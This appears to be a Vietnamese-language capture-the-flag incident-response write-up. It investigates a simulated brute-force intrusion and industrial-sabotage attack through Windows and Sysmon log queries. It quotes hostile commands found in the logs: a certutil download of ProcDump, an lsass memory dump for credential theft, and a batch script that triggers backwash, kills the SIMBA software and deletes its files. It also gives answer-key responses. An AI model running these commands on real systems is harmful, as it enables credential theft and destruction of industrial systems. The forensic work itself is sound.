# Hafnium APT

## Scenario

You work as a soc analyst for a consulting firm that specializes in digital forensics and incident response. You are assigned to investigate a security incident that occurred at a manufacturing plant that produces electronic components. The plant uses a variety of industrial control systems (ICS) to manage their production lines and other critical operations.

The security team at the plant detected suspicious network activity from an external IP address associated with the Hafnium threat actor group.

Your task is to investigate the incident and determine the extent of the compromise, the attacker's objectives, and the potential impact on the plant's operations. You have been provided with log files from the plant's servers and workstations, which include Windows event logs and TeamViewer logs. You must analyze the logs and gathering information about the attacker's activity.

## Questions

#### Q1: What is the name of the threat detected by Windows Defender?

Tìm Windows ID 1117 ghi lại sự kiện Windows Defender thực thi hành động với malware:

![image.png](image.png)

![image.png](image%201.png)

Windows Defender đã phát hiện và thực hiện `Remove` đối với quá trình tải `Procdump` bằng `Cerutil` , 2 sự kiện riêng biệt cách nhau khoảng 2 phút.

ProcDump là công cụ hợp pháp thuộc Sysinternals, thường được dùng để troubleshooting và phân tích tiến trình. Tuy nhiên trong trường hợp này, nó có thể đã bị attacker lợi dụng để dump bộ nhớ của tiến trình gì đó quan trọng.

→ `Trojan:Win32/Ceprolad.A`

#### Q2: What was the full URL that Windows Defender blocked an archive from being downloaded?

```jsx
C:\Windows\System32\certutil.exe -urlcache -split -f https://download.sysinternals.com/files/Procdump.zip procdump.zip

```

#### Q3: What was the full command used by the attacker to successfully download the archive?

Vì các process trước bị Windows Defenders phát hiện và remove trước khi kịp hoàn thành, ta có thể thử tìm ID 1 ghi lại process có command line chứa `procdump` để tìm process đã chạy thành công:

![image.png](image%202.png)

`Procdump.zip` vẫn được tải về bằng `certutil.exe` với lệnh: 

```jsx
certutil.exe  -urlcache -split -f "https://download.sysinternals.com/files/Procdump.zip" procdump.zip
```

Có khả năng attacker đã tắt service Windows Defenders sau khi phát hiện lệnh của mình bị ảnh hưởng.

#### Q4: Which user account was the attacker using when the archive was successfully downloaded to the host?

![image.png](image%203.png)

→ `Administrator` trên máy `POOPCONTROLLER`

#### Q5: What command was used by the attacker on the host to try and disable Windows Defender via the command line?

Đúng như giả thuyết vừa rồi, thử tìm process có image `sc.exe` - một tool dùng để xem trạng thái, bật/tắt, cấu hình, tạo hoặc xóa các Windows Services thường được kẻ xấu lợi dụng:

```jsx
event.code: 1 and winlog.event_data.Image: "C:\Windows\System32\sc.exe"
```

![image.png](image%204.png)

Vậy đúng như những gì ta đoán, sau khi phát hiện lệnh của mình bị can thiệp và không xử lý được, attacker đã chuyển sang tắt `WinDefend` bằng `sc.exe`

#### Q6: Provide the date and time when Windows Defender's real-time protection was disabled.

Tìm id 5001: Defender real-time protection bị tắt.

![image.png](image%205.png)

Đúng thời gian ở câu trên cùng với hostname.

→ `2021-03-12 08:21`

#### Q7: Which version of ProcDump did the attacker run on the host?

```jsx
event.code:1 and winlog.event_data.Image: *procdump*
```

![image.png](image%206.png)

→ 10.0

Ngoài ra ta cũng thấy attacker đã dùng procdump để dump bộ nhớ của `lsass.exem` - Tiến trình Local Security Authority Subsystem Service của Windows, nơi lưu trữ các thông tin xác thực nhạy cảm trong RAM (như NTLM hash, Kerberos tickets, và đôi khi cả mật khẩu dạng rõ).

#### Q8: Where is the executable located on the disk that was targeted by Procdump to dump its process memory?

→ `C:\Windows\System32\lsass.exe`

#### Q9: What was the location of the dump file created from the process dumped with Procdump?

File dump tên `lsass.dmp` , tìm ID 11 File Creation:

```jsx
event.code:11 and winlog.event_data.TargetFilename : *lsass.dmp*
```

![image.png](image%207.png)

→ `C:\tmp\lsass.dmp` 

#### Q10: Provide the SHA256 hash value of the Teamviewer installation to check if the legitimate version was installed.

![image.png](image%208.png)

Tên file là `TeamViewer_.exe` khá khả nghi, nhiều khả năng là masquerading với TeamViewer thật sự, được tải từ Chrome trong thư mục `C:\Users\MrPoop\Downloads\` 

Sau đó là  tạo một Scheduled Task **có tên** `TVInstallRestore`, sử dụng TeamViewer executable để thực hiện thao tác `/RESTORE` mỗi khi người dùng đăng nhập Windows, nhiều khả năng là Persistence.

![image.png](image%209.png)

→ `D256F177A3DD8E7346B3FA9D32C4690B611F104E7CE175E99C5757BE6EEF229B` 

![image.png](image%2010.png)

Tuy nhiên dò hash của file được install trên hệ thống thì có vẻ là TeamViewer legit.

#### Q11: What was the domain looked up in the first DNS query done by the TeamViewer application after it was installed?

Tìm ID 22 ghi lại phân giải DNS:

```jsx
event.code:22 and winlog.event_data.Image: *TeamViewer*
```

![image.png](image%2011.png)

→ `router7.teamviewer.com`

#### Q12: Determine how the attacker gained access to the Administrator account. What is the type of the attack?

```jsx
event.code: 4625 and winlog.event_data.TargetUserName : *administrator*
```

![image.png](image%2012.png)

Từ `20:26:38` đến `20:26:52` ghi lại tận 1000 lần đăng nhập thất bại với TargetUserName là administrator. Đây là hành vi của `Brute-Force Attack` 

![image.png](image%2013.png)

Dò 4624 ghi lại đăng nhập thành công thì phát hiện attacker đã thành công đăng nhập vào hệ thống bằng tài khoản `Administrator` với `LogonType=3` - Network với workstation là `FancyPoodle` , đia chỉ IP là `8.36.216.58` 

#### Q13: What IP address can we send to the Firewall team for blocking?

→ `8.36.216.58`

#### Q14: What was the hostname from where the attacker launched their attack?

→ `FancyPoodle`

#### Q15: Provide the first timestamp from the logs where you can see the attacker was successful in logging.

→ `2021-03-11 20:26`

#### Q16: When the attacker successfully logged into the host using RDP for the first time?

Đăng nhập bằng RPD thường để lại LogonType=10:

```jsx
event.code: 4624 and winlog.event_data.LogonType : 10 and winlog.event_data.IpAddress : "8.36.216.58"
```

![image.png](image%2014.png)

→ `2021-03-12 08:03`

#### Q17: When did the attacker log off from the first RDP session?

![image.png](image%2015.png)

Ta sẽ thử duyệt qua event.code:23:

![image.png](image%2016.png)

→ `2021-03-12 08:45`

#### Q18: What command did the attacker run on the host which would've helped him understand what Antivirus software was running on the system?

```jsx
event.code: 1 and winlog.event_data.ParentImage: *cmd.exe*
```

![image.png](image%2017.png)

→ `tasklist`

#### Q19: Which command did the attacker run on the host that would have helped him understand the network interface configuration of the host?

![image.png](image%2018.png)

→ `ipconfig /all`

#### Q20: What was the name of the user account added by the attacker?

![image.png](image%2019.png)

→ `Administrator1` , ngoài ra attacker còn thêm user này vào nhóm `administrators` của domain.

#### Q21: Based on information from the public, the first visual signs of raw sewage spilling into the river from the plant were around 14:00 local time on March 12th, 2021. According to the plant technicians, it would take at least 45 minutes for the plant to excrete sewage into the river once the backwash mode was activated. A file was created on the system that matches the above timelines and, based on its content, could likely have been used by the attackers to initiate the plant backwash. What was the name of this file?

![image.png](image%2020.png)

Có một file khả nghi tên `backwash.bat` được tải về trên user `Administrator` bằng `Chrome` vào lúc `11:09`, trùng với thông tin của câu hỏi cung cấp.

#### Q22: Which application was responsible for downloading the malicious file to the host?

→ `Chrome.exe`

#### Q23: From which website was this malicious file downloaded?

Để rõ hơn thì ta sẽ dò Sysmon ID 15:

![image.png](image%2021.png)

→ `[ZoneTransfer]  ZoneId=3  ReferrerUrl=https://wetransfer.com/` 

#### Q24: After this file was downloaded, the attacker appeared to have moved it to another directory on the host. What was the new path of the file?

![image.png](image%2022.png)

→ `C:\backwash.bat`

#### Q25: Based on the available logs, there are limited indications that the downloaded malicious file was executed on the host. Provide the earliest timestamp which shows proof of the file being executed on the host.

Ta sẽ dò ID 1 lấy mốc thời gian xung quanh `11:09` 

![image.png](image%2023.png)

Có một tiến trình gọi tới cmd.exe và sau đó timeout 30 giây vào 11:10.

→ `2021-03-12 11:10`

#### Q26: What command contained in the malicious file, if successfully run on the host, would you expect to have initiated the plant’s backwash mode

Lại quay lại ID 15, ta có thể tìm được contents của file từ đây:

![image.png](image%2024.png)

```jsx
start "C:\Program Files\ifak\SIMBA#4.3\Simba.exe --function backwash --interruptable no"  timeout /t 30 /nobreak  taskkill /F /IM simba.exe /T  taskkill /F /IM simba.exe /T  taskkill /F /IM simba.exe /T  taskkill /F /IM simba.exe /T  taskkill /F /IM simba.exe /T  DEL /F /Q "C:\Program Files\ifak\SIMBA#4.3\*"  
```

**Bước 1: Khởi chạy SIMBA với chức năng Backwash**

```
start "C:\Program Files\ifak\SIMBA#4.3\Simba.exe --function backwash --interruptable no"
```

- `Simba.exe`: Phần mềm SIMBA# của ifak, dùng mô phỏng hệ thống xử lý nước và nước thải.
- `--function backwash`: Yêu cầu thực hiện chức năng backwash.
- `--interruptable no`: Yêu cầu chức năng chạy không thể bị ngắt theo tham số của ứng dụng.

**Bước 2: Chờ 30 giây (Khớp với cmd ta tìm được ở câu trước)**

```
timeout /t 30 /nobreak
```

Mục đích: Cho quá trình backwash có thời gian hoạt động trước khi thực hiện các hành động tiếp theo.

**Bước 3: Kill tiến trình SIMBA**

```
taskkill /F /IM simba.exe /T
```

Lệnh này được lặp lại 5 lần.

Việc lặp lại có thể nhằm đảm bảo tiến trình SIMBA bị kết thúc, mặc dù một lần thực thi thành công thường đã đủ.

**Bước 4: Xóa các file của SIMBA**

```
DEL /F /Q "C:\Program Files\ifak\SIMBA#4.3\*"
```

Hậu quả: Các file trong thư mục cài đặt SIMBA bị xóa, khiến ứng dụng có thể không khởi chạy được nữa.

![image.png](image%2025.png)

#### Q27: Prior to switching to a manual override, the technicians attempted to open the modified Simba plant simulation software application in order to stop the backwash sequence. However, they could not get the application to launch. What command from the attacker's script would have rendered the application unusable?

→ `DEL /F /Q "C:\Program Files\ifak\SIMBA#4.3\*"`

## **Tổng quan Timeline**

Cuộc tấn công diễn ra trong hai ngày 11–12/03/2021, bắt đầu bằng việc attacker dò mật khẩu để chiếm quyền truy cập tài khoản Administrator, sau đó triển khai các công cụ phục vụ đánh cắp thông tin xác thực, duy trì quyền truy cập và cuối cùng thực hiện hành vi phá hoại hệ thống điều khiển công nghiệp (ICS).

| Thời gian | Hoạt động | Mô tả |
| --- | --- | --- |
| **11/03/2021 20:26:38–20:26:52** | Initial Access – Brute Force | Attacker từ IP `8.36.216.58`, hostname `FancyPoodle`, thực hiện khoảng 1.000 lần đăng nhập thất bại vào tài khoản Administrator. Sau đó đăng nhập thành công. |
| **12/03/2021 08:03** | Remote Access | Attacker thiết lập phiên đăng nhập RDP đầu tiên vào máy `POOPCONTROLLER`. |
| **Sau khi truy cập** | Discovery | Attacker sử dụng `tasklist` để kiểm tra các tiến trình/phần mềm đang chạy và `ipconfig /all` để thu thập thông tin cấu hình mạng. |
| **12/03/2021 08:16–08:18** | Defense Evasion – AV Detection | Windows Defender phát hiện và Remove các lần tải ProcDump thông qua `certutil.exe`, gắn nhãn `Trojan:Win32/Ceprolad.A`. |
| **12/03/2021 08:21** | Defense Evasion | Attacker sử dụng `sc.exe` để tắt service Windows Defender. Event ID 5001 xác nhận Real-time Protection đã bị vô hiệu hóa. |
| **Sau khi Defender bị tắt** | Credential Access | Attacker tải và chạy ProcDump phiên bản 10.0, nhắm đến `C:\Windows\System32\lsass.exe` để dump bộ nhớ, tạo file `C:\tmp\lsass.dmp`. |
| **Giai đoạn hậu xâm nhập** | Persistence / Remote Access | Attacker triển khai TeamViewer. Hệ thống ghi nhận DNS query đến `router7.teamviewer.com` và Scheduled Task `TVInstallRestore`. Hash của executable được kiểm tra và có dấu hiệu tương ứng với TeamViewer hợp pháp. |
| **Giai đoạn hậu xâm nhập** | Privilege / Account Manipulation | Attacker tạo tài khoản `Administrator1` và thêm tài khoản này vào nhóm Administrators của domain. |
| **12/03/2021 08:45** | Session Termination | Phiên RDP đầu tiên của attacker kết thúc. |
| **12/03/2021 11:09** | Delivery | Attacker sử dụng Chrome tải file `backwash.bat` từ `wetransfer.com` về máy. |
| **12/03/2021 11:10** | Execution | Có bằng chứng thực thi liên quan đến script, thể hiện qua hoạt động `cmd.exe` và `timeout /t 30`. |
| **Giai đoạn phá hoại ICS** | Impact – System Sabotage | Script chứa lệnh khởi chạy SIMBA với chức năng Backwash, chờ 30 giây, kết thúc tiến trình `simba.exe` nhiều lần và xóa các file trong thư mục cài đặt SIMBA. |
| **12/03/2021 khoảng 14:00** | Operational Impact | Theo thông tin được cung cấp trong scenario, xuất hiện dấu hiệu nước thải thô tràn ra sông. Với độ trễ tối thiểu 45 phút từ khi kích hoạt Backwash, thời điểm kích hoạt phải không muộn hơn khoảng 13:15. |